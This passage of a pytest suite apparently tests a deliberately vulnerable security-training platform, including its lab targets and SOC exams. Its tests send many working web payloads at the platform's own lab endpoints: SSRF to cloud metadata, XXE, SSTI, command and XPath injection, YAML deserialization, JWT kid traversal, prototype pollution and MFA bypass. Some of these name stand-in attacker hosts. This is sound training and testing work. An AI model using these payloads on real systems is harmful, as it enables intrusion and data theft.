            "/forgot-password",
            data={"email": "resetuser@example.org", "csrf_token": tok_fp},
            follow_redirects=True,
        )
        assert r_fp.status_code == 200
        assert b"If an active account matches that email address, a password reset link has been sent." in r_fp.data
        assert len(sent_emails) == 1
        mail = sent_emails[0]
        m_tok = re.search(r"/reset-password/([A-Za-z0-9_-]+)", mail["visitor_body"])
        assert m_tok, "Reset URL missing in visitor_body"
        reset_token = m_tok.group(1)
        assert reset_token not in mail["admin_body"] and "/reset-password/" not in mail["admin_body"]

        # Also confirm unknown email returns identical generic message without sending mail
        r_fp_unknown = c_fp.post(
            "/forgot-password",
            data={"email": "nobody@example.org", "csrf_token": extract_csrf(c_fp.get("/forgot-password").data)},
            follow_redirects=True,
        )
        assert b"If an active account matches that email address, a password reset link has been sent." in r_fp_unknown.data
        assert len(sent_emails) == 1

        # 3. Weak password is rejected on /reset-password/<token>
        r_rp_page = c_fp.get(f"/reset-password/{reset_token}")
        assert r_rp_page.status_code == 200 and b"New Password" in r_rp_page.data
        r_weak = c_fp.post(
            f"/reset-password/{reset_token}",
            data={"new_password": "password", "csrf_token": extract_csrf(r_rp_page.data)},
            follow_redirects=False,
        )
        assert r_weak.status_code == 200 and b"too common" in r_weak.data

        # 4. Valid password reset updates password, revokes prior sessions, and burns token (single-use)
        new_pw = "NewMastermind#2026!"
        r_ok = c_fp.post(
            f"/reset-password/{reset_token}",
            data={"new_password": new_pw, "csrf_token": extract_csrf(c_fp.get(f"/reset-password/{reset_token}").data)},
            follow_redirects=False,
        )
        assert r_ok.status_code == 302 and "/login" in (r_ok.headers.get("Location") or "")

        # Replay of used reset token fails
        assert c_fp.get(f"/reset-password/{reset_token}").status_code == 400

    # Existing session from before password reset is revoked
    assert c.get("/report/export", follow_redirects=False).status_code == 302

    # 5. Sign in with new password succeeds, then test Delete Account validation + deletion
    r_relog = login_student(c, "resetuser", new_pw, app_mod)
    assert r_relog.status_code == 302
    assert c.get("/dashboard").status_code == 200

    # Wrong confirmation username or wrong password must not delete account
    tok_prof = extract_csrf(c.get("/profile").data)
    r_bad_del = c.post(
        "/profile/delete-account",
        data={"confirm_username": "wrongname", "current_password": new_pw, "csrf_token": tok_prof},
        follow_redirects=True,
    )
    assert b"exact username (resetuser) to confirm" in r_bad_del.data

    r_bad_pw = c.post(
        "/profile/delete-account",
        data={"confirm_username": "resetuser", "current_password": "WrongPassword#1", "csrf_token": extract_csrf(c.get("/profile").data)},
        follow_redirects=True,
    )
    assert b"Current password did not match" in r_bad_pw.data

    # Valid confirmation + password permanently deletes user and clears session
    r_del = c.post(
        "/profile/delete-account",
        data={"confirm_username": "resetuser", "current_password": new_pw, "csrf_token": extract_csrf(c.get("/profile").data)},
        follow_redirects=False,
    )
    assert r_del.status_code == 302 and "/register" in (r_del.headers.get("Location") or "")
    assert c.get("/dashboard", follow_redirects=False).status_code == 302
    with closing(sqlite3.connect(app_mod.DB)) as conn:
        assert conn.execute("SELECT COUNT(*) FROM platform_users WHERE username='resetuser'").fetchone()[0] == 0


def test_books_splunk_siem_and_proctored_practical_exams(pclient):
    import json as json_mod

    c, app_mod = pclient
    assert login_student(c, app_mod=app_mod).status_code == 302

    # 1. Dashboard shows Books Hub & Role Certification Exams without breaking 20-lab counters
    r_dash = c.get("/dashboard")
    assert r_dash.status_code == 200
    assert b"Academy Books Hub" in r_dash.data
    assert b"Official Role Certification Exams" in r_dash.data
    assert b"0 / 62" in r_dash.data

    # 2. Books Hub & Book Detail pages render cleanly
    for path, needle in (
        ("/books", b"Red Team &amp; Offensive VAPT"),
        ("/books/red-team", b"BAM-CPT"),
        ("/books/soc-blue-team", b"SOC 01: Phishing Email Header"),
    ):
        r = c.get(path)
        assert r.status_code == 200 and needle in r.data
        assert not re.search(rb"<script(?![^>]*\bsrc=)", r.data, re.I)

    # 3. Pure Blue Team SOC Workbench (Phishing + Incident Artifact Triage)
    r_siem_hub = c.get("/siem")
    assert r_siem_hub.status_code == 200 and b"SOC Blue Team &amp; Phishing Defense" in r_siem_hub.data
    r_siem_lab = c.get("/siem/soc-bruteforce-triage")
    assert r_siem_lab.status_code == 200 and b"Captured Incident Artifacts" in r_siem_lab.data
    csrf_tok = extract_csrf(r_siem_lab.data)

    r_spl = c.post(
        "/api/siem/soc-bruteforce-triage/query",
        json={"query": "src_ip=185.220.101.47 | stats count by src_ip, status"},
        headers={"X-CSRF-Token": csrf_tok},
    )
    assert r_spl.status_code == 200
    spl_json = r_spl.get_json()
    assert spl_json["mode"] == "table" and spl_json["total_matched"] >= 2
    assert any(row.get("src_ip") == "185.220.101.47" for row in spl_json["rows"])

    # Also test query containing UNION keyword on WAF lab does NOT trigger Academy WAF 403
    r_spl_waf = c.post(
        "/api/siem/soc-waf-sqli-bypass/query",
        json={"query": "index=waf_logs UNION | table src_ip, status, bytes_out"},
        headers={"X-CSRF-Token": csrf_tok},
    )
    assert r_spl_waf.status_code == 200

    # Submit wrong answers -> rejected; valid investigation answers -> solved (+120 pts)
    r_bad_siem = c.post(
        "/siem/soc-bruteforce-triage/submit",
        data={
            "csrf_token": csrf_tok,
            "ans_q1": "1.2.3.4",
            "ans_q2": "wrong",
            "ans_q3": "wrong",
            "ans_q4": "wrong",
        },
        follow_redirects=True,
    )
    assert b"Investigation incomplete" in r_bad_siem.data

    r_ok_siem = c.post(
        "/siem/soc-bruteforce-triage/submit",
        data={
            "csrf_token": extract_csrf(r_bad_siem.data),
            "ans_q1": "185.220.101.47",
            "ans_q2": "priya.nair",
            "ans_q3": "Hydra/9.5",
            "ans_q4": "2026-12-16T02:14:33Z",
        },
        follow_redirects=True,
    )
    assert r_ok_siem.status_code == 200 and b"Investigation Verified" in r_ok_siem.data

    # 4. Certification Exams Hub + Plan-B Proctored 60-Min Practical Exam (`cpt`)
    r_exams = c.get("/exams")
    assert r_exams.status_code == 200 and b"BAM-CPT" in r_exams.data and b"BAM-CSOC" in r_exams.data
    r_room = c.get("/exam/cpt")
    assert r_room.status_code == 200
    assert "camera=(self)" in (r_room.headers.get("Permissions-Policy") or "")

    # Pre-flight hardware check is mandatory
    r_no_cam = c.post(
        "/exam/cpt/start",
        data={"csrf_token": extract_csrf(r_room.data), "rules_accepted": "1", "camera_ready": "0"},
        follow_redirects=True,
    )
    assert b"Pre-flight hardware check" in r_no_cam.data

    # Launch Attempt #1
    r_start1 = c.post(
        "/exam/cpt/start",
        data={"csrf_token": extract_csrf(r_no_cam.data), "rules_accepted": "1", "camera_ready": "1"},
        follow_redirects=True,
    )
    assert r_start1.status_code == 200 and b"ATTEMPT #1/2" in r_start1.data
    assert not re.search(rb"<script(?![^>]*\bsrc=)", r_start1.data, re.I)

    # Trigger Plan-B Proctoring Violation: Strike 1 warns, Strike 2 auto-dismisses & starts 7-day cooldown
    csrf_exam = extract_csrf(r_start1.data)
    r_strike1 = c.post(
        "/api/exam/cpt/proctor",
        json={"event": "tab_blur", "detail": "test blur 1"},
        headers={"X-CSRF-Token": csrf_exam},
    ).get_json()
    assert r_strike1["terminated"] is False and "WARNING (1/2)" in r_strike1["warning"]

    r_strike2 = c.post(
        "/api/exam/cpt/proctor",
        json={"event": "tab_blur", "detail": "test blur 2"},
        headers={"X-CSRF-Token": csrf_exam},
    ).get_json()
    assert r_strike2["terminated"] is True and r_strike2["status"] == "DISMISSED"

    # During 7-day cooldown, starting Attempt #2 is blocked cleanly
    r_cool = c.get("/exam/cpt")
    assert r_cool.status_code == 200 and b"7-Day Mandatory Retake Cooldown Active" in r_cool.data
    r_blocked_start = c.post(
        "/exam/cpt/start",
        data={"csrf_token": extract_csrf(r_cool.data), "rules_accepted": "1", "camera_ready": "1"},
        follow_redirects=True,
    )
    assert b"7-day retake cooldown active" in r_blocked_start.data

    # Simulate 7 days elapsed -> Attempt #2 (Final Chance) opens!
    with closing(sqlite3.connect(app_mod.DB)) as conn:
        conn.execute("UPDATE exam_attempts SET retry_after_ts = ? WHERE exam_slug = 'cpt'", (int(time.time()) - 10,))
        conn.commit()

    r_ready2 = c.get("/exam/cpt")
    assert b"Attempt #2 of 2" in r_ready2.data
    r_start2 = c.post(
        "/exam/cpt/start",
        data={"csrf_token": extract_csrf(r_ready2.data), "rules_accepted": "1", "camera_ready": "1"},
        follow_redirects=True,
    )
    assert r_start2.status_code == 200 and b"ATTEMPT #2/2" in r_start2.data

    # Grab Attempt #2 ID and exploit live dynamic /exam-target/<aid>/ endpoints to earn 3/4 stages (75% pass)
    m_aid = re.search(r"/exam-target/(\d+)/", r_start2.data.decode("utf-8"))
    assert m_aid
    aid = int(m_aid.group(1))

    # Stage 1: robots.txt -> dynamic OpenAPI doc_path -> Stage 1 Flag + sso_key
    r_rob = c.get(f"/exam-target/{aid}/robots.txt")
    assert r_rob.status_code == 200
    m_doc = re.search(rf"/exam-target/{aid}(/api-docs-[a-f0-9]+)", r_rob.data.decode("utf-8"))
    assert m_doc
    doc_json = c.get(f"/exam-target/{aid}{m_doc.group(1)}").get_json()
    f1, sso_key = doc_json["stage1_flag"], doc_json["sso_diag_key"]

    # Stage 2: Session Fixation + X-Internal-Key -> Stage 2 Flag + admin_oid
    sso_json = c.post(
        f"/exam-target/{aid}/sso/fixate",
        data={"sid": "fixed123", "role": "analyst"},
        headers={"X-Internal-Key": sso_key},
    ).get_json()
    f2 = sso_json["stage2_flag"]
    m_oid = re.search(r"/api/v3/records/(\d+)", sso_json["next_hint"])
    assert m_oid
    admin_oid = m_oid.group(1)

    # Stage 3: BOLA + Mass Assignment tier=executive -> Stage 3 Flag
    rec_json = c.post(
        f"/exam-target/{aid}/api/v3/records/{admin_oid}",
        data={"tier": "executive"},
    ).get_json()
    f3 = rec_json["stage3_flag"]

    # Submit Stages 1, 2, 3 (75%) and click Finish & Grade Exam -> PASSES & auto-issues BAM-CPT Role Cert!
    csrf_s = extract_csrf(r_start2.data)
    for sid_val, flag_val in (("stage1", f1), ("stage2", f2), ("stage3", f3)):
        r_sub = c.post(
            "/exam/cpt/submit-stage",
            data={"csrf_token": csrf_s, "stage_id": sid_val, "answer": flag_val},
            follow_redirects=True,
        )
        assert r_sub.status_code == 200 and b"Verified" in r_sub.data
        csrf_s = extract_csrf(r_sub.data)

    r_fin = c.post("/exam/cpt/finish", data={"csrf_token": csrf_s}, follow_redirects=True)
    assert r_fin.status_code == 200 and b"BAM-CPT-" in r_fin.data
    m_cert = re.search(r"(BAM-CPT-[A-F0-9]+)", r_fin.data.decode("utf-8"))
    assert m_cert
    cert_code = m_cert.group(1)

    # Verify page shows Official Proctored Role Certification & Proctoring seal
    r_ver = c.get(f"/verify/{cert_code}")
    assert r_ver.status_code == 200
    assert b"Official Proctored Role Certification" in r_ver.data
    assert b"PROCTORED // FULLSCREEN + CAMERA VERIFIED" in r_ver.data

    # 5. Permanent Lockout after failing Attempt #2 (`csoc` SIEM Exam)
    r_csoc_room = c.get("/exam/csoc")
    r_c1 = c.post(
        "/exam/csoc/start",
        data={"csrf_token": extract_csrf(r_csoc_room.data), "rules_accepted": "1", "camera_ready": "1"},
        follow_redirects=True,
    )
    assert r_c1.status_code == 200 and b"Live Randomized Incident Telemetry Workbench" in r_c1.data
    # Verify randomized CSOC SIEM query endpoint works
    r_csoc_q = c.post(
        "/api/exam/csoc/siem-query",
        json={"query": "index=waf_logs status=200"},
        headers={"X-CSRF-Token": extract_csrf(r_c1.data)},
    )
    assert r_csoc_q.status_code == 200 and r_csoc_q.get_json()["total_matched"] == 1

    # Finish Attempt #1 with 0% -> Cooldown
    r_c1_fin = c.post("/exam/csoc/finish", data={"csrf_token": extract_csrf(r_c1.data)}, follow_redirects=True)
    assert b"7-Day Mandatory Retake Cooldown Active" in r_c1_fin.data

    with closing(sqlite3.connect(app_mod.DB)) as conn:
        conn.execute("UPDATE exam_attempts SET retry_after_ts = ? WHERE exam_slug = 'csoc'", (int(time.time()) - 10,))
        conn.commit()

    # Attempt #2 fails with 0% -> PERMANENTLY_LOCKED
    r_c2 = c.post(
        "/exam/csoc/start",
        data={"csrf_token": extract_csrf(c.get("/exam/csoc").data), "rules_accepted": "1", "camera_ready": "1"},
        follow_redirects=True,
    )
    r_c2_fin = c.post("/exam/csoc/finish", data={"csrf_token": extract_csrf(r_c2.data)}, follow_redirects=True)
    assert b"Certification Permanently Locked (2 / 2 Attempts Used)" in r_c2_fin.data
    assert json_mod  # keep import used cleanly


def test_cartkart_ecommerce_and_nexuscorp_office_targets(pclient):
    import base64
    import json as json_mod

    c, app_mod = pclient
    assert login_student(c, app_mod=app_mod).status_code == 302

    # 1. Verify Strict Separation: SOC Blue Team Book has ZERO Red Team offensive modules,
    #    while Red Team Book holds 20 Bank + 8 CartKart + 20 NexusCorp = 48 unique modules!
    from books_siem import BOOKS_BY_SLUG, SIEM_LABS
    assert len(BOOKS_BY_SLUG["soc-blue-team"]["bank_modules"]) == 0
    assert len(BOOKS_BY_SLUG["soc-blue-team"]["target_modules"]) == 0
    assert len(BOOKS_BY_SLUG["soc-blue-team"]["siem_modules"]) == 8
    assert len(SIEM_LABS) == 8
    assert len(BOOKS_BY_SLUG["red-team"]["bank_modules"]) == 20
    assert len(BOOKS_BY_SLUG["red-team"]["target_modules"]) == 34

    r_targets = c.get("/targets")
    assert r_targets.status_code == 200
    assert b"CartKart Online Shopping Store" in r_targets.data
    assert b"NexusCorp Workplace Portal" in r_targets.data

    r_soc_book = c.get("/books/soc-blue-team")
    assert r_soc_book.status_code == 200
    assert b"SOC 07: Kubernetes" in r_soc_book.data
    assert b"SQL Injection Authentication Bypass" not in r_soc_book.data

    r_rt_book = c.get("/books/red-team")
    assert r_rt_book.status_code == 200 and b"NexusCorp 01: Pre-Auth SSO Session Fixation" in r_rt_book.data

    captured_flags = {}

    def grab_html_flag(html_bytes: bytes) -> str:
        m_f = re.search(r"(FLAG\{bam_[^\}]+\})", html_bytes.decode("utf-8", errors="replace"))
        assert m_f, "Expected FLAG{bam_...} in response"
        return m_f.group(1)

    # 2. All 8 Unique CartKart E-Commerce Exploits
    captured_flags["shop_price_tamper"] = grab_html_flag(
        c.post("/shop/checkout", data={"product_id": "quantum-workstation", "qty": "1", "unit_price": "1"}).data
    )
    captured_flags["shop_coupon_stack"] = grab_html_flag(
        c.post("/shop/coupon/apply", data={"code": "SAVE25,SAVE25,SAVE25,SAVE25"}).data
    )
    gql_schema = c.post("/shop/graphql", json={"query": "{ __schema { types { name } } }"}).get_json()
    assert "claimVendorRebate" in str(gql_schema)
    captured_flags["shop_graphql_introspect"] = c.post(
        "/shop/graphql", json={"query": "mutation { claimVendorRebate }"}
    ).get_json()["data"]["claimVendorRebate"]["flag"]
    captured_flags["shop_nosql_search"] = c.post(
        "/shop/flash-search", json={"vip_pin": {"$ne": "invalid"}}
    ).get_json()["flag"]
    captured_flags["shop_proto_pollution"] = c.post(
        "/shop/prefs/merge", json={"__proto__": {"isAdmin": True}}
    ).get_json()["flag"]
    r_cache = c.get("/shop/promo-banner", headers={"X-Forwarded-Host": "evil.cdn.example"})
    assert "Poisoned" in (r_cache.headers.get("X-Cache") or "")
    captured_flags["shop_cache_poison"] = r_cache.get_json()["flag"]
    r_cors = c.get("/shop/api/wallet-token", headers={"Origin": "https://attacker.example"})
    assert r_cors.headers.get("Access-Control-Allow-Origin") == "https://attacker.example"
    assert r_cors.headers.get("Access-Control-Allow-Credentials") == "true"
    captured_flags["shop_cors_wallet"] = r_cors.get_json()["flag"]
    captured_flags["shop_crlf_voucher"] = grab_html_flag(
        c.get("/shop/voucher?note=hi%0d%0aSet-Cookie:pwn=1").data
    )
    captured_flags["shop_invoice_ssrf"] = c.post(
        "/shop/api/invoice-fetch", json={"invoice_url": "http://169.254.169.254/latest/meta-data/iam"}
    ).get_json()["flag"]
    captured_flags["shop_csrf_address"] = c.post(
        "/shop/account/shipping-update",
        json={"address": "Attacker Warehouse", "payout_upi": "attacker@upi"},
        headers={"Origin": "https://evil-promo.example"},
    ).get_json()["flag"]
    captured_flags["shop_flash_race"] = c.post(
        "/shop/flash-redeem", json={"promo_drop": "DIWALI500", "burst": 5}
    ).get_json()["flag"]
    captured_flags["shop_order_idor"] = grab_html_flag(c.get("/shop/orders/1001").data)
    captured_flags["shop_xml_xxe"] = grab_html_flag(
        c.post(
            "/shop/seller/xml-import",
            data={"xml_payload": '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///shop/internal/merchant-secret">]><catalog><item><sku>&xxe;</sku></item></catalog>'},
        ).data
    )
    captured_flags["shop_review_xss"] = c.post(
        "/shop/review", json={"product": "quantum-workstation", "comment": "<script>alert(1)</script>"}
    ).get_json()["flag"]

    # 3. All 20 Unique NexusCorp Enterprise / API / Cloud Exploits
    c.get("/corp/login?sid=FIXED_SID_999")
    r_sso = c.post("/corp/login?sid=FIXED_SID_999", data={"username": "kiran.patel", "password": "Nexus@2026"})
    assert "corp_sid=FIXED_SID_999" in " ".join(r_sso.headers.getlist("Set-Cookie"))
    captured_flags["corp_session_fixation"] = grab_html_flag(r_sso.data)
    captured_flags["corp_api_bola"] = c.get("/corp/api/v1/employees/1?include=secrets").get_json()["flag"]
    captured_flags["corp_api_bfla"] = c.post(
        "/corp/api/v1/admin/promote", json={"username": "kiran.patel", "role": "it_admin"}
    ).get_json()["flag"]
    assert b"Check 49" in c.post("/corp/it-desk/memo-preview", data={"memo": "Check {{7*7}}"}).data
    captured_flags["corp_ssti_memo"] = grab_html_flag(
        c.post("/corp/it-desk/memo-preview", data={"memo": "{{config.VAULT_SECRET}}"}).data
    )
    captured_flags["corp_oauth_redirect"] = c.get(
        "/corp/oauth/authorize?client_id=nx_portal&redirect_uri=https://evil.test/nexuscorp.local/steal"
    ).get_json()["flag"]
    captured_flags["corp_saml_comment"] = c.post(
        "/corp/sso/saml", json={"name_id": "admin@nexuscorp.local<!--evil-->.attacker.tld"}
    ).get_json()["flag"]
    captured_flags["corp_host_reset"] = c.post(
        "/corp/password-reset",
        data={"email": "ciso@nexuscorp.local"},
        headers={"X-Forwarded-Host": "trap.evil.tld"},
    ).get_json()["flag"]
    assert c.get("/corp/audit/export").status_code == 403
    captured_flags["corp_verb_tamper"] = c.post(
        "/corp/audit/export", headers={"X-HTTP-Method-Override": "GET"}
    ).get_json()["flag"]
    captured_flags["corp_xpath_ad"] = c.post("/corp/ad-lookup", data={"uid": "' or '1'='1"}).get_json()["flag"]
    captured_flags["corp_cmd_ping"] = c.post("/corp/netops/ping", data={"host": "10.0.0.1; id"}).get_json()["flag"]
    captured_flags["corp_zip_slip"] = c.post(
        "/corp/contracts/extract", data={"entry_path": "../../config/override.json"}
    ).get_json()["flag"]
    captured_flags["corp_yaml_deser"] = c.post(
        "/corp/devops/lint", data={"yaml_text": "cmd: !!python/object/apply:os.system ['id']"}
    ).get_json()["flag"]

    jwt_hdr = base64.urlsafe_b64encode(json_mod.dumps({"alg": "HS256", "kid": "../../../dev/null"}).encode()).decode().rstrip("=")
    jwt_pay = base64.urlsafe_b64encode(b'{"role":"ciso"}').decode().rstrip("=")
    captured_flags["corp_jwt_kid"] = c.post("/corp/api/v2/vault", json={"token": f"{jwt_hdr}.{jwt_pay}.sig"}).get_json()["flag"]
    captured_flags["corp_mfa_bypass"] = c.post("/corp/mfa/verify", json={"otp": [], "verified": True}).get_json()["flag"]
    pin_dbg = c.get("/corp/api/v1/otp-debug").get_json()["expected_pin"]
    captured_flags["corp_otp_predict"] = c.post("/corp/mfa/otp-check", json={"pin": pin_dbg}).get_json()["flag"]
    captured_flags["corp_cloud_cname"] = c.post(
        "/corp/cloud-assets/claim-check", data={"subdomain": "cdn-legacy.nexuscorp.local"}
    ).get_json()["flag"]
    captured_flags["corp_ws_hijack"] = c.post(
        "/corp/ws/dispatch", json={"action": "dump_tickets"}, headers={"Origin": "https://evil.example"}
    ).get_json()["flag"]
    captured_flags["corp_api_batch"] = c.post(
        "/corp/api/v1/batch", json={"guesses": [f"{i:04d}" for i in range(55)]}
    ).get_json()["flag"]
    captured_flags["corp_smuggle_clte"] = c.post(
        "/corp/gateway/desync", headers={"X-TE-Chunked": "1", "X-CL-Mismatch": "1"}
    ).get_json()["flag"]
    captured_flags["corp_git_secrets"] = grab_html_flag(c.get("/corp/build-meta/.git/HEAD").data)

    # 4. Submit all 34 flags (14 CartKart + 20 NexusCorp) and confirm 34 / 34 solved
    assert len(captured_flags) == 34
    assert len(set(captured_flags.values())) == 34  # Every single flag is distinct!
    r_wrong = c.post(
        "/range/shop_price_tamper/submit",
        data={"csrf_token": extract_csrf(c.get("/range/shop_price_tamper").data), "flag": "FLAG{wrong}"},
        follow_redirects=True,
    )
    assert b"Incorrect flag" in r_wrong.data

    for slug, flag_val in captured_flags.items():
        app_mod._HTTP_FLOOD_WINDOW.clear()
        tok = extract_csrf(c.get(f"/range/{slug}").data)
        r_ok = c.post(f"/range/{slug}/submit", data={"csrf_token": tok, "flag": flag_val}, follow_redirects=True)
        assert r_ok.status_code == 200 and b"Target Flag Verified" in r_ok.data

    assert b"34 / 34" in c.get("/targets").data

    # 5. Quick check of one Blue Team K8s & Cloud Audit lab (`soc-k8s-escape`) + Phishing headers
    r_k8s = c.post(
        "/api/siem/soc-k8s-escape/query",
        json={"query": "namespace=prod-vault"},
        headers={"X-CSRF-Token": extract_csrf(c.get("/siem/soc-k8s-escape").data)},
    )
    assert r_k8s.status_code == 200 and r_k8s.get_json()["total_matched"] == 1

    r_phish = c.get("/soc/soc-phishing-headers")
    assert r_phish.status_code == 200 and b"Phishing Email Header" in r_phish.data

    # 6. Standalone Websites (CartKart & NexusCorp) have ZERO Academy sidebar chrome
    r_shop_ui = c.get("/shop/")
    assert r_shop_ui.status_code == 200 and b"CartKart" in r_shop_ui.data
    assert b"// CYBER ACADEMY" not in r_shop_ui.data and b"Certification Exams" not in r_shop_ui.data
    r_corp_ui = c.get("/corp/")
    assert r_corp_ui.status_code == 200 and b"NexusCorp" in r_corp_ui.data
    assert b"// CYBER ACADEMY" not in r_corp_ui.data and b"Certification Exams" not in r_corp_ui.data

    # 7. Tabbed Multi-Range Labs & Solutions Hub render cleanly without Splunk/Plan-B jargon
    for url_check, needle in (
        ("/labs?tab=cartkart", b"CartKart E-Commerce Store Labs"),
        ("/labs?tab=nexuscorp", b"NexusCorp Enterprise Workplace Labs"),
        ("/labs?tab=soc", b"SOC Blue Team"),
        ("/solutions?tab=cartkart", b"CartKart 09:"),
        ("/solutions?tab=nexuscorp", b"NexusCorp 01:"),
        ("/solutions?tab=soc", b"SOC 01:"),
    ):
        resp_tab = c.get(url_check)
        assert resp_tab.status_code == 200 and needle in resp_tab.data
        assert b"Splunk" not in resp_tab.data and b"Plan-B" not in resp_tab.data

    # 8. Private Presentation Showcase Account seeds 100% completion across all tracks cleanly
    with app_mod.app.app_context():
        cdb = app_mod.get_db()
        app_mod._seed_showcase_account(cdb, 1, app_mod.utcnow())
        cdb.commit()
        sc_user = cdb.execute("SELECT * FROM platform_users WHERE LOWER(username) = 'arnab.showcase'").fetchone()
        assert sc_user is not None
    with app_mod.app.test_request_context("/"):
        app_mod._auto_issue_newly_completed(sc_user)

    c_show = app_mod.app.test_client()
    r_show_login = c_show.post(
        "/login",
        data={
            "csrf_token": extract_csrf(c_show.get("/login").data),
            "username": "arnab.showcase",
            "password": app_mod.DEFAULT_SHOWCASE_PASS,
        },
        follow_redirects=False,
    )
    assert r_show_login.status_code == 302
    session_cookies = [sc for sc in r_show_login.headers.getlist("Set-Cookie") if sc.startswith("rockbank_platform_session=")]
    assert session_cookies and "Expires=" not in session_cookies[0] and "Max-Age=" not in session_cookies[0]
    r_show_dash = c_show.get("/dashboard")
    assert b"62 / 62" in r_show_dash.data
    assert b"top-profile-pill" in r_show_dash.data and b"@arnab.showcase" in r_show_dash.data and b"My Profile" in r_show_dash.data and b"sidebar-footer" in r_show_dash.data
    assert b"34 / 34" in c_show.get("/targets").data
    assert b"Certified (100%)" in c_show.get("/exams").data

    r_css = c_show.get("/static/css/platform.css")
    assert r_css.status_code == 200 and b"overflow-y:auto" in r_css.data

    c_anon = app_mod.app.test_client()
    r_login_page = c_anon.get("/login")
    assert r_login_page.status_code == 200 and b"Create New Student Account (Sign Up)" in r_login_page.data

    # 9. Browser HTML hardening, non-crashing malformed inputs, 404 isolation, no hint spoilers, and 3-method Solutions
    html_hdrs = {"Accept": "text/html,application/xhtml+xml"}
    for html_post_url, payload, must_have in (
        ("/shop/graphql", {"query": "mutation { claimVendorRebate }"}, b"CartKart Product GraphQL Explorer"),
        ("/shop/flash-search", {"vip_pin": "1234"}, b"VIP Flash-Sale Hardware Vault"),
        ("/shop/prefs/merge", {"payload": '{"__proto__":{"isAdmin":true}}'}, b"Storefront User Preferences"),
        ("/corp/netops/ping", {"host": "10.0.0.1; id"}, b"NetOps Gateway Ping Diagnostics"),
        ("/corp/ad-lookup", {"uid": "' or '1'='1"}, b"Active Directory XPath Lookup"),
        ("/corp/contracts/extract", {"entry_path": "../../config/override.json"}, b"Vendor Contract Archive Extractor"),
        ("/corp/build-meta", {"probe": ".git/HEAD"}, b"CI_DEPLOY_SECRET="),
    ):
        r_html = c_show.post(html_post_url, data=payload, headers=html_hdrs)
        assert b"<!doctype html>" in r_html.data.lower()
        assert must_have in r_html.data
        assert b"// CYBER ACADEMY" not in r_html.data

    r_bad_batch = c_show.post("/corp/api/v1/batch", data={"count": "abc"}, headers=html_hdrs)
    assert r_bad_batch.status_code == 400 and b"Invalid batch count" in r_bad_batch.data
    assert b"<!doctype html>" in r_bad_batch.data.lower()

    r_audit_403 = c_show.get("/corp/audit/export", headers=html_hdrs)
    assert r_audit_403.status_code == 403
    assert b"Compliance Audit Export" in r_audit_403.data
    assert b"Wait" not in r_audit_403.data and b"method overrides" not in r_audit_403.data.lower()

    # 25+ 404s on /shop/* or /corp/* must return standalone 404s and NOT trigger Academy IP ban
    for i in range(15):
        rs = c_show.get(f"/shop/fuzz-missing-{i}", headers=html_hdrs)
        rc = c_show.get(f"/corp/fuzz-missing-{i}", headers=html_hdrs)
        assert rs.status_code == 404 and b"Storefront Page Not Found" in rs.data
        assert rc.status_code == 404 and b"Workplace Resource Not Found" in rc.data
    assert c_show.get("/dashboard").status_code == 200

    # Signed-in students can use Burp Suite Proxy/Repeater (consistent UA across login & labs) and rapid Intruder requests on /shop and /corp,
    # while unauthenticated scanners hitting / or /shop stay blocked 403.
    app_mod._BANNED_IPS.clear()
    c_burp = app_mod.app.test_client()
    burp_ua = "Mozilla/5.0 BurpSuite/2026"
    r_burp_login = c_burp.post(
        "/login",
        data={
            "csrf_token": extract_csrf(c_burp.get("/login", headers={"User-Agent": burp_ua}).data),
            "username": "arnab.showcase",
            "password": app_mod.DEFAULT_SHOWCASE_PASS,
        },
        headers={"User-Agent": burp_ua},
        follow_redirects=False,
    )
    assert r_burp_login.status_code == 302
    assert c_burp.get("/shop/", headers={"User-Agent": burp_ua}).status_code == 200
    assert c_burp.get("/corp/", headers={"User-Agent": burp_ua}).status_code == 200
    # Signed-in student copying session cookie from browser into ANY pentest CLI/proxy tool works inside /shop & /corp without killing the browser session!
    for cli_ua in ("sqlmap/1.8", "ffuf/v2.1", "Nikto/2.5", "nuclei/3.2", "python-requests/2.34.2", "curl/8.7.1", "OWASP ZAP/2.15"):
        assert c_burp.get("/shop/", headers={"User-Agent": cli_ua}).status_code == 200
        assert c_burp.get("/corp/", headers={"User-Agent": cli_ua}).status_code == 200
    assert c_burp.get("/dashboard", headers={"User-Agent": burp_ua}).status_code == 200
    assert c_anon.get("/shop/", headers={"User-Agent": "python-requests/2.34.2"}).status_code == 403
    app_mod._BANNED_IPS.clear()

    for sol_tab in ("cartkart", "nexuscorp"):
        r_sol_tab = c_show.get(f"/solutions?tab={sol_tab}")
        assert r_sol_tab.status_code == 200
        assert b"Browser / DevTools / Burp Method (No Extra Software Needed)" in r_sol_tab.data
        assert b"Burp Suite Proxy" in r_sol_tab.data
        assert b"1-Paste Browser Console" in r_sol_tab.data
        assert b"Copy JS" in r_sol_tab.data
        assert b"Why This Bug Works" in r_sol_tab.data
        assert b"{BASE}" not in r_sol_tab.data

    # 10. Critical-only security email alerts + Public Reviews API (with CORS + XSS filtering)
    import types
    noisy_posts = []
    monkeypatch_mod = __import__("pytest")
    orig_webhook = os.environ.get("MAIL_WEBHOOK_URL")
    orig_alerts_tests = os.environ.get("OPS_ALERTS_IN_TESTS")
    orig_alerts_sync = os.environ.get("OPS_ALERTS_SYNC")
    orig_post = app_mod.http_client.post
    try:
        os.environ["MAIL_WEBHOOK_URL"] = "https://script.google.com/macros/s/fake/exec"
        os.environ["OPS_ALERTS_IN_TESTS"] = "1"
        os.environ["OPS_ALERTS_SYNC"] = "1"
        app_mod._ALERT_COOLDOWN.clear()
        app_mod.http_client.post = lambda url, json=None, timeout=10, allow_redirects=True: noisy_posts.append(json) or types.SimpleNamespace(status_code=200)

        # Loopback and low-risk python-requests script hits get blocked 403 but do NOT spam Gmail
        app_mod._BANNED_IPS.clear()
        assert c_anon.get("/", headers={"User-Agent": "python-requests/2.34.2"}, environ_base={"REMOTE_ADDR": "130.211.95.68"}).status_code == 403
        assert len(noisy_posts) == 0
        app_mod._BANNED_IPS.clear()
        assert c_anon.get("/login", headers={"User-Agent": "sqlmap/1.8"}, environ_base={"REMOTE_ADDR": "127.0.0.1"}).status_code == 403
        assert len(noisy_posts) == 0

        # Real external critical scanner (sqlmap) from public IP triggers critical alert email
        app_mod._BANNED_IPS.clear()
        assert c_anon.get("/login", headers={"User-Agent": "sqlmap/1.8"}, environ_base={"REMOTE_ADDR": "203.0.113.45"}).status_code == 403
        assert len(noisy_posts) == 1
        app_mod._BANNED_IPS.clear()
    finally:
        app_mod.http_client.post = orig_post
        if orig_webhook is None:
            os.environ.pop("MAIL_WEBHOOK_URL", None)
        else:
